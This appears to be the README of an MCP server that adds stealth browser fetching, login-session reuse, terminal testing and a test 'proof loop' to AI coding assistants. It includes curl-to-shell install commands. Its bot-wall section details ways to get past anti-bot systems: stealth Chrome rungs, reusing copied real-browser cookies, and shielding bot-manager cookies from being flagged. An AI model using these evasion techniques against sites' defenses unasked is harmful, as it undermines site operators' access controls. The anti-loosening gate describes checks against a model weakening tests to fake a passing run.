# e2e-proof-mcp

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="docs/assets/hero-dark.svg">
  <img alt="e2e-proof-mcp: a browser and a terminal feeding the run, audit, fix, rerun loop that ends in a proven check" src="docs/assets/hero-light.svg" width="1280">
</picture>

One install and every Claude Code, Codex, Crush or OpenCode project gets e2e testing: a real browser for web apps, a sandboxed terminal for CLIs and TUIs, a proof loop that runs your suite and classifies every failure, and page fetching with citations. Wire it up once at user scope and stop thinking about it.

MCP (Model Context Protocol) lets an AI assistant call tools provided by an external server. Claude Code (Anthropic), Codex (OpenAI), Crush and OpenCode are AI coding assistants that run in your terminal. This server is an MCP server: install it once and every project they work in gets a browser, page fetcher, test runner and more.

## Contents

- [Quick start](#quick-start)
- [What you get](#what-you-get)
- [Browse and fetch](#browse-and-fetch)
  - [How it layers in](#how-it-layers-in)
  - [Page fetching with web\_fetch](#page-fetching-with-web_fetch)
  - [Bot walls and the correction ladder](#bot-walls-and-the-correction-ladder)
- [Sites behind a login](#sites-behind-a-login)
- [Authenticated end-to-end tests](#authenticated-end-to-end-tests)
- [Test-suite builder](#test-suite-builder)
- [Terminal and CLI testing](#terminal-and-cli-testing)
- [Proof loop and anti-loosening gate](#proof-loop-and-anti-loosening-gate)
- [GUI demo videos](#gui-demo-videos)
- [Sharing the browser between agents](#sharing-the-browser-between-agents)
- [How it works](#how-it-works)
  - [When browsers close](#when-browsers-close)
  - [Profile cleanup at start-up](#profile-cleanup-at-start-up)
  - [WebGL and the host GPU](#webgl-and-the-host-gpu)
  - [Running e2e suites on a shared machine](#running-e2e-suites-on-a-shared-machine)
  - [Local files and local servers](#local-files-and-local-servers)
- [Install in depth](#install-in-depth)
  - [Requirements](#requirements)
  - [Getting a current Node.js](#getting-a-current-nodejs)
  - [Older Linux hosts (glibc older than 2.28)](#older-linux-hosts-glibc-older-than-228)
  - [Hosts without Chromium's sandbox](#hosts-without-chromiums-sandbox)
  - [Installing from a clone](#installing-from-a-clone)
  - [Session tool permissions](#session-tool-permissions)
  - [Registering by hand](#registering-by-hand)
  - [Updating](#updating)
  - [Which version you have](#which-version-you-have)
- [Configuration](#configuration)
- [Untrusted content and prompt injection](#untrusted-content-and-prompt-injection)
  - [What gets marked](#what-gets-marked)
  - [Outbound exfiltration guards](#outbound-exfiltration-guards)
  - [What this does not fix](#what-this-does-not-fix)
- [License](#license)

---

## Quick start

You need Claude Code, Codex, Crush or OpenCode installed, and about 170 MB free for the browser it downloads. The installer takes care of Node.js. The full list is in [Requirements](#requirements).

**Linux / macOS**

```bash
bash -c "$(curl -fsSL https://raw.githubusercontent.com/odysseyalive/e2e-proof-mcp/main/install.sh)"
```

**Windows PowerShell**

```powershell
irm https://raw.githubusercontent.com/odysseyalive/e2e-proof-mcp/main/install.ps1 | iex
```

The installer checks Node (fetching a current one if needed), downloads the source, installs dependencies, builds, downloads Chromium and checks it launches, then registers the server at user scope. It prints a diff of what it changes so you can see exactly what happened. Details in [Install in depth](#install-in-depth).

**Verify it worked.** Restart Claude Code, run `/mcp` in any project, and look for the `mcp__e2e-proof-mcp__*` tools. In Codex, `/mcp` shows the same connection. In OpenCode run `/mcps` (or `opencode mcp list`) and look for `e2e-proof-mcp` connected; its tools are `e2e_proof_mcp_*`. To check the server on its own:

```bash
npm run smoke
```

The full deterministic gate (build, tests, smoke) is one command.

```bash
npm run gate
```

**First thing to try.** Ask Claude to fetch a page: "fetch https://example.com and summarize it." That goes through `web_fetch` and comes back with the page text, structured citations and a page-health check.

[&#8593; Back to contents](#contents)

## What you get

Forty-eight tools total. Twenty-three are the wrapped `browser_*` set (navigate, snapshot, click, screenshot, and the rest). The twenty-five custom ones, grouped by what they do:

**Browse and fetch.** `web_fetch` stealth-renders any URL and returns readable text with citation metadata and page-health data. See [Browse and fetch](#browse-and-fetch).

**Sites behind a login.** `session_login`, `session_status`, `session_solve_challenge`, `session_attach` capture and reuse authenticated browser sessions (a "session" here means saved cookies and storage from a real login, so the browser stays logged in across projects). See [Sites behind a login](#sites-behind-a-login).

**Authenticated end-to-end tests.** `session_scaffold_tests` generates a deterministic Playwright E2E test suite wired to a captured session. See [Authenticated end-to-end tests](#authenticated-end-to-end-tests).

**Test-suite builder.** `suite_scaffold`, `suite_audit`, `suite_methodology`, `suite_select` carry a full e2e (end-to-end) test-suite methodology: scaffold, audit, playbook, and test selection from a committed feature inventory (`e2e-features.json`). After a code change, `suite_select` picks which existing tests to run and which to review; it works alongside any existing suite. See [Test-suite builder](#test-suite-builder).

**Terminal and CLI testing.** `term_start`, `term_keys`, `term_shot`, `term_settle`, `term_stop` drive a program in a sandboxed terminal pane for testing command-line tools. See [Terminal and CLI testing](#terminal-and-cli-testing).

**Proof loop and gate.** `proof_run` takes the configured command (`e2e-suite.config.json` `proof.run`), runs `env.up`/`env.down` around it, hands the report to `suite_audit`, and writes a proof record under `.e2e-proof/proof/`. See [Proof loop and anti-loosening gate](#proof-loop-and-anti-loosening-gate).

**GUI demo videos.** `movie_record`, `movie_script_save`, `movie_script_list`, `movie_list`, `movie_clean` record short captioned videos of an interface change. See [GUI demo videos](#gui-demo-videos).

**Sharing the browser.** `browser_lease_acquire`, `browser_lease_release` hold the shared browser for a multi-step turn. `browser_status` lists every browser open on the machine, with its `e2eSlot`, `renderLane` and `pendingWalls` fields showing who holds the machine-wide slots and which bot-wall windows are waiting. See [Sharing the browser between agents](#sharing-the-browser-between-agents).

[&#8593; Back to contents](#contents)

## Browse and fetch

### How it layers in

Claude's built-in WebFetch returns page text. That's it. OpenCode's built-in `webfetch` is the same shape: text only, no rendering and no citation metadata.

When this server takes over that job, every fetch also comes back with structured citation metadata (author, date, publisher in CSL-JSON, plus the page's lead image from `og:image` or `twitter:image` when it has one, so a product listing comes back with its photo), a page-health classification (paywall, soft-404, parked, login-wall, error-page when the site answered with its own error page or the page carried almost no readable text, internal-error when `web_fetch` itself failed rather than the site refusing anything, blocked, awaiting-human when a bot-check window is waiting for you to solve it, and unreachable when the network, DNS or host failed before any site answered, which is never reported as a wall), and CMS detection. Claude doesn't ask for any of that. It's just sitting there when Claude summarizes a page or pulls a quote.

The other thing the built-in can't do is render. Single-page apps, JavaScript-heavy dashboards, pages behind consent walls. `web_fetch` runs a real headless Chromium with a stealth context, so it sees what a person would see.

This server has nothing to do with web search. Claude runs its own native WebSearch on Anthropic's infrastructure. Codex and OpenCode use their own search tools. The steering directive the installer adds to `~/.claude/CLAUDE.md` (and, for OpenCode, the note listed in its `instructions`) tells the agent to follow up search results by visiting the top URLs with `web_fetch`, so the citations and page-health data are there when it summarizes. The server handles that page-visit part. The client does the searching.

### Page fetching with web\_fetch

`web_fetch` stealth-renders a URL (HTML or PDF), returns readable text plus the citation and health data described in [How it layers in](#how-it-layers-in). A page that lists posts (Reddit subreddit listings and search results) returns one entry per post as its text, giving title, url, date, author, score and comments in the page's own order, with only the posts the page rendered without scrolling. Entries whose URL is off the page's site or carries credentials are dropped.

**A moved page is found again from the home page.** Sometimes a session read of a page other than the home page comes back HTTP 403, 404 or 410, an error page (`fetchStatus: "error-page"`: a 4xx, or next to no readable text), or behind a bot wall. The read uses `session`, or the saved `wall-<host>` clearance a plain fetch already reads with. When that happens, `web_fetch` opens the site's home page in that same session and looks for the page the way a person would. For a search URL (the term in `q`, `query`, `_nkw`, `k`, `search`, `s`, `term` and the like), it types the term into the home page's own search box and submits it. For any other URL, it follows the same-site link whose path and text share at least half of the old URL's words. Then it reads the page it found, once. The result carries `rediscovered` with `staleUrl`, `url`, `how` (`search-box` or `link`), `sameAsStale` and `fetchStatus`. It sits inside the untrusted-content fence, because the site's own page chose that URL. A note tells the agent to update wherever it stored the old URL: a skill, an index or a data file. The server can't edit those itself. Until the agent updates it, the server keeps a remap in `walls/rediscovered.json` (owner-only, same site only, 30 days). A later fetch of the old URL goes to the new one and says so with `rediscovered.remapped`. A search is remapped as a pattern, so other terms follow it too. A remap whose new address fails as well is dropped. If the walk leads back to the same URL (eBay's search box does, and that page walls), the note says the URL is correct and the failure is a wall. Nothing is remapped. If the home page doesn't read either, nothing more is tried. Each host and kind of path gets at most one rediscovery per wall-rules cooldown (30 minutes shipped), or one a day after a wall or a same-URL result. The home page passes the same wall gate and render budget as any fetch, so a host `web_fetch` has stopped for or is resting gets no request. A rate limit (HTTP 429) never starts one. Only on the local (stdio) surface.

**When the page loads but is the wrong one, pass `rediscover: true`.** A page can come back `ok` and still not be the page the caller wanted, such as a search page with no listings or a page about something else. Only the caller can tell, so `web_fetch({url, session, rediscover: true})` runs the same rediscovery on an `ok` read. It has the same limits: the same session rule (`session`, or a saved `wall-<host>` clearance), the same once-per-cooldown hold per host and kind of path, the same wall gate and render budget on the home page, and local (stdio) only. A remap the URL already had is dropped first, since it led to the wrong page. A read the wall handling held, a window waiting on the human, a login wall, a rate limit, a server error or an unreachable host gets no rediscovery even with the flag, and a note says why.

### Bot walls and the correction ladder

When `web_fetch` hits a CAPTCHA or bot wall, the server classifies the wall and walks a correction ladder, trying different browser configurations until one reads the page or the budgets run out. The wall classes are `challenge` (a CAPTCHA), `fingerprint` (bot detection), `rate-limit` (429 / Retry-After), `policy` (the site blocks anonymous automated access) and `unknown-wall`. The bot walls recognised by their markup include Cloudflare, DataDome, LiteSpeed, F5 and Imperva's "Pardon Our Interruption" page.

**The ladder.** Each rung is a correction the server can try, in order:

1. **baseline** -- the stealth headless Chrome that every fetch starts with.
2. **host-headers** -- added only when a user rule in `walls/rules.json` writes headers for this host and path. Not in the shipped ladder.
3. **gpu** -- enables WebGL rendering on the host's GPU, per host, only when a wall is seen and the host has a usable GPU. A rule's `gpu: false` turns it off for a host.
4. **solve-profile** -- launches real Chrome (when present) on the host's persistent `wall-<host>` identity profile, reusing the cookies and storage the human earned there. Runs only when no other Chrome holds that profile directory.
5. **headed-virtual** -- runs real Chrome headed on a private Xvfb display. Linux only, requires Xvfb on PATH. The user's own display, session bus and Wayland handle are stripped from the environment; it never touches them.
6. **human-window** -- opens a real Chrome window for the person to solve the challenge. On Hyprland (Lua config) it opens off screen, on the special workspace `e2e-proof`, without taking the focus: a challenge that clears by itself in a real browser is never seen, and after 20 seconds a desktop notification asks for the person, with a "Show the window" action that brings it to their workspace. Elsewhere the window opens in view and the notification is sent at once (Linux only). The window closes by itself once the page is readable, a PDF included, or once the site turns out to refuse the real Chrome too. Otherwise it stays open for up to 1 hour, is never closed for being idle, and closes with its server. A window that runs out unanswered does not count against the day's window budget. When a link redirects to another site and that site is the walled one (a `doi.org` link to a publisher), the fetch is handed over to it once: its own limits, saved clearance and window apply, and nothing is recorded against the site that only redirected. If nobody solves it, the fetch returns `awaiting-human`; a later fetch to the same host notifies again, at most once per host every 5 minutes. Only one window per host is open across all servers on the machine.
7. **human-harvest** -- returns the content of the page the human's window showed once it cleared, noted "read from the human's window". Used only when the retry with the saved clearance is still walled and the URL matches exactly. This is a human rung: it runs inside the window's capture, never as an automatic retry.

`new-headless` is defined but deferred (not available in this build) until it is measured on a host without Chrome for Chromium's new headless mode.

**Budgets and hard caps.** Every budget is per host and path shape, rolling 24 hours, shared across all servers on the machine:

| Budget | Shipped default | Hard cap / floor |
|---|---|---|
| Automatic rungs per fetch | 3 | cap 5 |
| Automatic wall-clock per fetch | 60 s | cap 120 s |
| Walled renders per key per day | 12 | cap 30 |
| Human windows per host per day | 2 | cap 3 |
| Cooldown after a full pass fails | 30 min | floor 5 min |
| Minimum interval between renders | 2 s | floor 350 ms, cap 60 s |

A user rule in `walls/rules.json` can lower a ceiling or raise a floor. It can never raise a ceiling past the hard cap or lower a floor past the hard floor. 429 and `Retry-After` are obeyed: the cooldown is at least 60 seconds and at most 24 hours, whatever the header says.

**Exhausted.** When every correction has been tried and the page is still walled, the key (host + path shape) is marked `exhausted` for 7 days. The same happens when 3 consecutive rate-limit answers arrive on one key with no successful read between them (each within 24 hours after the previous answer's Retry-After rest ended); the reason is `rate-limited`. While exhausted, every fetch of that host and shape returns at once with zero requests and zero windows. The result carries a `wallState: "exhausted"` field, a `searchQuery` for the agent to use, and the reason (one of `solved-still-walled`, `windows-spent`, `no-display`, `attempts-spent`, `rate-limited`). A new server version, a new browser, or a change to the wall rules resets the fingerprint key and re-opens exhausted keys. A `wall_rules reset` clears the exhausted state but keeps a live rate-limit cooldown until it expires, so the next 429 after a reset re-enters the streak and can re-exhaust immediately.

**When a wall is exhausted, the agent must search first.** The exhausted result tells the agent to run a web search (the `searchQuery` is a starting point), read the top results with `web_fetch`, and then call `wall_report`. The server does not search anything itself. This is not optional: `wall_report` refuses until it has verified findings.

**`wall_report`** writes a bug report for the user to file. It refuses unless at least one finding is an http(s) URL off the walled site that `web_fetch` reads `ok`. Each finding is re-read by the server (at most 5) in a verification read: a plain render in a short-lived browser that runs no page script (`javaScriptEnabled: false`), blocks service workers, and judges every request (redirect hops included) by its full URL and the store's own key before it is sent. A request to the walled site or a host `web_fetch` has stopped for is failed unsent, and a read that tried does not count. A finding whose page opened a worker, a WebSocket or a popup does not count either (those are channels outside the per-request gate; service workers are blocked outright). Because scripts are off, a finding page whose content depends on client-side JavaScript reads not-ok and the agent picks another source. A render whose page redirects onto a key `web_fetch` has stopped for (exhausted, policy or cooldown) is stopped at the first request there: 1 request in practice; at most 4 measured when the blocked server answers within ~10 ms (in-key redirect chain); never loops. The landing is recorded for that key (`landings24h` in `wall_rules list`) and spends no budget. The result is that key's own constant text and does not name the redirect target. While the store holds a stopped key, sub-resource requests the page makes to that key (scripts, stylesheets, fetch/XHR, beacons, cross-site frames' own requests) are blocked inside Chrome by `Network.setBlockedURLs` on the page target and each child target it starts; blocked requests write nothing to the store and spend no budget. The report contains the server version, browser kind and Chrome major version, GPU state, fingerprint key, wall class, vendor, rungs tried and their timestamps, and the number of windows in the last 24 hours. It prints each key's path shape (e.g. `*.json` or `/r/`, at most two segments) but never the full path, the query or the fragment. It never contains a cookie, session contents, page text from the walled site, an IP address of the machine running the server, or a file path. When the walled host is itself an IP literal, the report names it inside the fence. The report and the agent's findings are returned inside the untrusted-content envelope: host names and path shapes come from URLs `web_fetch` was asked to read and are never printed outside the fence. The server files nothing: the user pastes the report into a new issue.

**`wall_rules`** lets an agent see and manage what `web_fetch` learned. Its actions are `list`, `inspect`, `reset`, `disable`, `enable` and `pin`. It operates only on hosts that already walled on this machine. `list` shows each key's `landings24h` (redirect landings from other pages in the last 24 hours; record only, no budget spent). Its output (host names, path shapes, states and times) is returned inside the untrusted-content envelope because those names come from URLs `web_fetch` was asked to read. `reset` clears the exhausted state, policy, rest cooldown, failures, winner and pin, but a live rate-limit cooldown (from a 429 / Retry-After) is kept until it expires, and the 24-hour render and window counts stay, so the day's caps still hold. `disable` / `enable` turns corrections and windows off or on for a host (its renders still count). `pin` fixes a rung for a path shape. `wall_rules` cannot write headers or any text: a model-writable header would be a channel out to any host. Header rules are the human's.

**The `e2e-proof-mcp walls` CLI.** Run `e2e-proof-mcp walls list` to see every host the server learned a wall at, `inspect <host>` for one host, `reset <host> [pathShape]` to clear learned state (same as `wall_rules reset`), `edit` to open `walls/rules.json` in `$VISUAL` / `$EDITOR`, and `validate` to check that file. `walls/rules.json` is the user's own rules file, hand-edited or written by the CLI. It is the only place headers can be set.

**`E2E_PROOF_MCP_WALLS`** overrides the walls directory (default `<config>/e2e-proof-mcp/walls`). To manually reset a single host, delete `walls/learned/<host>.json`.

**One identity per host.** A host that walls twice gets a persistent browser identity: a `wall-<host>` profile directory holding the cookies and storage the human earned there. The clearance is saved as `wall-<host>` and every later fetch to that host reuses it until it lapses. The scope is exact-host: `www.example.com` and `example.com` are separate identities.

**The stop guard.** While the store holds any stopped key (exhausted or policy), every `web_fetch` render is guarded. The guard uses `Network.setBlockedURLs` (URL patterns from the store's stopped keys) on the page's own CDP target and on each child target the page starts (a cross-site frame's process, a dedicated or service worker), each child held at its start (`Target.setAutoAttach`) until its block list is in place. No CDP Fetch domain and no Playwright route on any target: either makes Chrome re-send a redirect hop with its headers in a non-native order, which a site's edge tells apart. Blocked requests are counted from `Network.loadingFailed` (`blockedReason` `inspector`); they write nothing to the store and spend no budget. A cooldown key is not stopped by this guard; it keeps only the per-hop redirect watch. When a stop changed what the page shows (a blocked script, stylesheet, document, fetch or XHR), the result carries a constant note with a count; it never names the blocked host. A result the stop changed is not cached. A page that reads as a wall while a stop also blocked some of its requests is still counted as a wall of the asked key: were it not, nothing would end its reads. On a caller-named session read (and a read with no stdio trust), the main-frame hop watch also runs: a redirect onto an exhausted or policy key stops the render and returns that key's result, with only the asked URL's exact path exempt. Every other stopped key, including another path under the same shape, is blocked. Gaps the guard does not cover are listed in [Untrusted content and prompt injection](#untrusted-content-and-prompt-injection).

**`browser_*` navigation gate.** `browser_navigate` and `browser_tabs` with action `new` are refused for a URL whose key is exhausted or policy, with `web_fetch`'s own error text, before any request is made. A named session the user bound passes (that login is exactly what the exhausted text offers); an unbound browser and an auto-bound `wall-` clearance are held to the gate. A cooldown is not refused: it is `web_fetch`'s own rest between renders and ends by itself. The gate checks only the URL in the tool's arguments; a URL with no scheme is completed as upstream completes it (http:// for localhost and loopback, https:// otherwise) so the guard judges the URL upstream will load. The per-hop redirect gate judges every hop except the asked path itself, including another path under the same shape and the same path in another letter case. The gate does not cover page sub-resources, redirects, link clicks, back/forward, or navigations triggered by `browser_evaluate` or `browser_run_code_unsafe`. The `browser_*` tools are the developer's step-by-step test browser, whose page fidelity is the product; the loop risk is the agent re-navigating, which the argument gate stops.

**`browser_*` auto-rebinding.** When `browser_navigate` or `browser_tabs` navigates to a host that has a saved `wall-<host>` clearance, the browser is automatically rebound to that clearance, unless the user has bound a named session (which is never overridden) or a rule sets `shareClearanceWithBrowserTools: false`.

**One window per host across servers.** At most one human-solve window is open per host, machine-wide, enforced by a marker file. A second server that needs a window for the same host sees the first server's window and opens none.

**What the server does not do.** It does not solve CAPTCHAs (a human does). It does not rotate IPs or use proxies. It does not circumvent rate limits (429 and Retry-After are obeyed, and per-host caps are ceilings, never targets). It does not perform web search (the agent searches; the server verifies what the agent found).

**Users' own agents.** When a wall is exhausted, the agent should search first (the result provides a `searchQuery`), verify the top results with `web_fetch`, and then call `wall_report` with what it found. The server enforces this: `wall_report` refuses without verified findings.

**Terms of service.** Users are responsible for the sites they read. A `policy` result is the site's answer: it means the site blocks anonymous automated access to that kind of path, and the advice is a login the human performs or the HTML page the site serves to readers. The server reads pages at low volume, with a human solving any challenge. This is not legal advice.

**Accepted limits.**

- A kill or shutdown mid-render can leave the walled site's own refreshed cookies in its identity profile.
- A CDN-dependent page reads degraded in the identity rung because every request off the walled host is aborted by `--host-resolver-rules` and a route, so off-site subresources are never loaded.
- An apex/www redirect (e.g. `example.com` redirecting to `www.example.com`) fails the identity rung because the scope is exact-host.
- A trailing-dot host (e.g. `example.com.`) and an IPv4-mapped IPv6 literal (e.g. `::ffff:127.0.0.1`) canonicalize to the bare host for budgets, store keys and clearance names, so they share one budget across spellings. The identity rung still fails closed for a trailing-dot URL: `hostResolverRules` excludes the bare host, so Chrome's resolver drops a name that carries the dot.
- Clearances saved before this release kept a two-label scope until the next solve.
- The proxy case (a machine behind an HTTP proxy) is unverified.
- Hosts with bundled Chromium but no Chrome still use the headless shell (`new-headless` rung deferred).

If Claude Code denies `session_solve_challenge`, the user can add the allow rule `mcp__e2e-proof-mcp__session_solve_challenge` (see [Session tool permissions](#session-tool-permissions)).

[&#8593; Back to contents](#contents)

## Sites behind a login

A "session" in this server means a saved set of cookies and browser storage from a real login, stored in a mode-600 file. You log in once in a headed browser window, and the session is reused across projects for debugging, page reads and test suites.

`session_login`, `session_status`, `session_solve_challenge`, and `session_attach` handle authenticated sessions across your projects. Capture a logged-in session once to a mode-600 storageState file, then reuse it for interactive debugging and generated Playwright test suites in whatever project you're working on. `session_solve_challenge` clears CAPTCHAs and bot walls the same way. `session_attach` binds a captured session to the `browser_*` tools so interactive browsing is authenticated too. For any login, call `session_login({headed:true})` and let the human handle the whole thing in the headed window. Password, 2FA, SSO, CAPTCHA, whatever the site throws. The window opens with a second tab holding an "I'm signed in, save it" button. Log in however the site needs, including hops to other sites, email links and 2FA, then press it. Nothing tries to guess when a login is finished, because every site does it differently. There is no time limit on the stdio surface, and closing the window cancels. An `attach:true` login runs in e2e-proof-mcp's own Chrome profile for that session name, kept under `~/.cache/e2e-proof-mcp/login-profiles/`, so a CAPTCHA you solve there once and the device cookies a sign-in leaves behind are still there next time. Sites like eBay wall a brand-new browser but wave through one they've seen before. Pass `profile:"temp"` for a throwaway one instead. Reads with `web_fetch({session})` and `session_status` probes run headless in a separate profile per session name, under `~/.cache/e2e-proof-mcp/read-profiles/`, so the site's cache and local storage carry over between consecutive reads that come back as content, instead of every read arriving as a brand-new device. A read that returns no content (a sign-in step, a bot wall, an error, or an interrupted read) resets that profile's stored state so nothing it saw carries forward. The login profile is never used for reads, because headless reads would leave their own bot-check state in it. The saved session file stays the source of truth: its cookies are loaded into the read profile on every read. After a read that comes back as page content, the refreshed cookies are written back to the file so the login keeps rolling forward, except bot-manager cookies (Akamai's `_abck` and `bm_*`, Radware's `__uzm*`, Cloudflare's, DataDome's and others). Those keep the values your own browser earned, because a headless browser's copies get flagged. Before the first headless write-back after a capture, a copy of the capture is kept beside it as `<name>.json.human`. If a session read hits a bot wall anyway, the error says so and points you to recapturing with `session_login({attach:true})`. Now, if a site turns away the fresh window but your everyday Chrome gets in fine, add `attach:true, profile:"system"`. That copies one of your real Chrome profiles (its cookies, not the caches) into the capture window, so whatever your browser has already earned with the site comes along. It works for any site, and Chrome can stay open while it runs. It copies the `Default` profile unless you name another with `profileDirectory:"Profile 1"`. The folder name is the end of "Profile Path" on `chrome://version`. Only that site's cookies are saved, and the copy is deleted afterwards. Because it hands over your real cookies, `profile:"system"` is restricted to the stdio surface. And it never saves on its own, even with `session_solve_challenge`. The window gets the "I'm signed in, save it" tab, and nothing is saved until you press it.

[&#8593; Back to contents](#contents)

## Authenticated end-to-end tests

The session you capture with `session_login` isn't just for interactive debugging. That same mode-600 storageState file can drive deterministic `npx playwright test` suites in any project, too. An "end-to-end test" (e2e test) is a script that drives a real browser through your app the way a user would, checking that the whole flow works. An agent drives the browser tools to discover a flow, then you freeze the known-good path as a `.spec.ts` that a runner replays with no model in the loop.

Scaffold one without leaving your project. Ask Claude to call `session_scaffold_tests` (it's right there in the tool list), and it writes a `playwright.config.ts`, a freshness-guard setup project, an example spec, and a README into the target directory. No session data, just the wiring.

```text
session_scaffold_tests({ session: "<name>", outDir: "/path/to/your/project" })
```

There's a CLI front door over the same generator, too.

```bash
npm run scaffold:e2e -- --session <name> --out /path/to/your/project
```

The generated config resolves the storageState from the same path `session_login` writes to. It honors `E2E_PROOF_MCP_SESSIONS`, then `XDG_CONFIG_HOME` or `APPDATA`, so it works on any machine without a hard-coded home directory. The setup project never logs in. It guards that the captured session is present and fresh, and points you back to `session_login` (headed) if it isn't. For CI, where the gitignored session file won't exist, point `STORAGE_STATE` at a file the job materializes from a masked secret. The generated `README.md` has the details.

[&#8593; Back to contents](#contents)

## Test-suite builder

Beyond the basic scaffold, four `suite_*` tools carry a full, project-agnostic e2e methodology. It was distilled from running a large production regression suite, so an AI assistant can build, maintain, and audit test suites the same disciplined way in any project. All project specifics (fixtures, selectors, credentials, what "test mode" means) stay in the target repo; the server ships only templates, playbook text, and a report parser.

- **`suite_scaffold`** writes the pack into a project. `driver` picks what the suite drives: `browser` (the default), `terminal` or `cli`. Every driver gets an environment guard and the `test-suite` skill; `terminal` and `cli` get the sandbox (`lib/sandbox.sh`), the shell library (`lib/goldens.sh`, `lib/cli-goldens.sh`, `lib/mask.py`, `lib/box.py`), and CLI goldens; their MCP driver is the five `term_*` tools (stdio only). The shell library and CLI goldens require python3. For `browser` the pack is: Playwright config with captured-session reuse, an environment guard driven by `e2e-suite.config.json` (your test-mode up/down commands, with took-effect verification), an ENFORCING page-integrity gate (rendered server errors, leaked template tokens, `undefined`/`NaN` text fail the test), report-only error capture, session-isolation rules, plus a generated `test-suite` skill that teaches the AI the run/author/audit discipline for that project. The skill is written twice, to `.claude/skills/test-suite/` for Claude Code and `.agents/skills/test-suite/` for Codex, because neither reads the other's folder. Crush and OpenCode read both (OpenCode also searches `.opencode/skills`, and it looks upward from the working directory), and each lists the skill once. Keep the two copies the same when you edit one.
- **`suite_audit`** runs a project's Playwright suite (`run: true`) or parses an existing report (`reportPath`) in any of the three supported formats (Playwright JSON, TAP, or a check()-style pass/FAIL log), and returns per-failure dossiers plus the adjudication rubric. Every failure is classified TEST-DEFECT (fix the script), PRODUCT-BUG (report and hand off; never relax an assertion to go green), or UPSTREAM-DRIFT (a program the product parses but does not own changed its output; fix the parser and refresh the fixture from a real capture, never weaken the live check). It also names any `e2e-features.json` feature marked `foreignInput` that has tests but no live check, even on a clean run. The judgment stays with the model; the tool makes the evidence cheap and structured.
- **`suite_select`** picks which of a project's existing tests to run after a code change and which to review, from a committed feature inventory (`e2e-features.json` at the project root: a map of working features by area to the tests that cover them). It returns the run set grouped by runner, the review set, the changed paths no area claims, and for Playwright a ready `specs` list for `suite_audit`. It runs no test, writes nothing, and needs nothing installed (the server runs its own helper copy). A selected run is fast feedback, not proof: the full suite stays the proof.
- **`suite_methodology`** is the playbook on demand (`overview` / `methodology` / `web` / `authoring` / `audit` / `inventory`), served from the same files the scaffolder installs, so there is exactly one source of truth. The `methodology` topic includes "Inputs you don't own" (live checks for programs the product parses but does not own).

`suite_scaffold`, `suite_audit`, `suite_methodology` and `suite_select` are all available on the stdio surface.

[&#8593; Back to contents](#contents)

## Terminal and CLI testing

`term_start`, `term_keys`, `term_shot`, `term_settle`, and `term_stop` drive a program in a sandboxed tmux pane for terminal and CLI test suites. `term_start` spawns the program inside the sandbox (isolated home, private tmux socket, no startup files), `term_keys` sends keystrokes, `term_shot` reads the screen, `term_settle` waits for output to stabilize, and `term_stop` ends the session. The shell library they call (`lib/goldens.sh`, `lib/mask.py`, `lib/box.py`) requires python3.

[&#8593; Back to contents](#contents)

## Proof loop and anti-loosening gate

`proof_run` (MCP) and the `e2e-proof` CLI run a project's suite, audit it, and route each result with no model in the loop that could loosen a test. The suite command, environment commands, report path and route switches all come from `e2e-suite.config.json` `proof.*`; nothing the caller passes reaches a command or an environment variable. Both are stdio-only.

```bash
# from a shell
e2e-proof --project /path/to/project
# failures come back with ids; route them in a second call
e2e-proof --project /path/to/project --verdicts verdicts.json
```

A verdict is `TEST_DEFECT`, `PRODUCT_BUG` or `FLAKE`. It routes and reports; it never changes a count, never edits a test and never makes a run green. `TEST_DEFECT` stops the loop. `FLAKE` reruns unchanged; a flaky run earns no proof record. The only path to a proof record (`.e2e-proof/proof/<run-id>.json`) is a round with no failure at all in a run that had no earlier failure.

The proof record holds the commit, the tree id, the suite files' blob ids, the counts and the duration. It is evidence, not attestation: a model running as the same user can write that file by hand, so nothing in this package re-checks one. To rely on a record, recompute the tree id and re-run the suite.

Every round runs the anti-loosening gate (`lib/gate.mjs`) before the suite starts. In the loop the gate compares the working tree against `HEAD` and blocks any uncommitted test that got weaker (a dropped `expect(`, a wider regex, a longer timeout, a loosened config entry), with no product-change exception. To keep such a change, commit it: the commit-msg hook and CI check accept it when the same commit carries the product change that explains it, or a `Test-Loosening-OK: <why>` trailer. A separate coverage check blocks when a user-visible surface (`changes.surfaces` paths) changed and no test file did; `No-Test-Needed: <why>` waives that one.

The gate and coverage check also ship as hook and CI templates under `.claude/skills/test-suite/hooks/`. Nothing is installed automatically. To opt in:

- **commit-msg hook** (`hooks/commit-msg.sample`): copy to `.git/hooks/commit-msg` and `chmod +x`. Blocks a commit on a loosening or uncovered change unless the message carries the matching trailer.
- **CI check** (`hooks/ci-gate.yml.sample`): copy to `.github/workflows/test-gate.yml` and make the `test-gate` check required. Checks every commit in the push against its own parent, using the gate script from the base commit so a change cannot rewrite the gate that judges it.
- **Stop hook** (`hooks/stop-notice.mjs` with `hooks/stop-notice.json.sample`): a Claude Code or Codex Stop hook that prints a one-line notice when the working tree touches a user-visible surface with no test file changed. It reads file names only, runs no test and stages nothing.

`e2e-proof --prove-tests` runs the proof rule: the tests a commit adds or changes must fail on the parent and pass on the commit. Each side runs in a temporary detached worktree. It is on-demand only, not part of pre-commit or CI.

[&#8593; Back to contents](#contents)

## GUI demo videos

A screenshot shows one state. When you're proposing a change to an interface, the interesting part is usually what happens when somebody uses it. The `movie_*` tools record that.

Write the mock-up as an HTML file (or pass the HTML as a string), save the walk-through as a named step list, and record it:

```text
movie_script_save({ name: "swap-companion", steps: [
  { action: "click", target: "[data-space=W1]", caption: "Select space W1" },
  { action: "click", target: "#swap", highlight: true, caption: "Nearby free seats light up" },
  { action: "click", target: "[data-seat=B1]", highlight: true, highlightStyle: "spotlight", caption: "Pick the new companion seat" }
]})
movie_record({ job: "seating-review", scriptName: "swap-companion",
  targets: [{ label: "mockup", file: "/path/to/seat-editor.html" }],
  viewports: ["desktop", "phone"], schemes: ["light", "dark"] })
```

That's four clips, one per viewport and color scheme. Each one has a visible cursor, a ripple on every click, the step captions along the bottom, highlight boxes where the step asks for them, and a corner badge with the target's label. Those overlays are drawn into the page itself, so none of them need ffmpeg. The steps are a closed set: `navigate`, `click`, `type`, `hover`, `press`, `wait`, `scroll`. There's no script evaluation and no file upload. Change the mock-up, call `movie_record` again with the same job and script, and the clips are replaced in place.

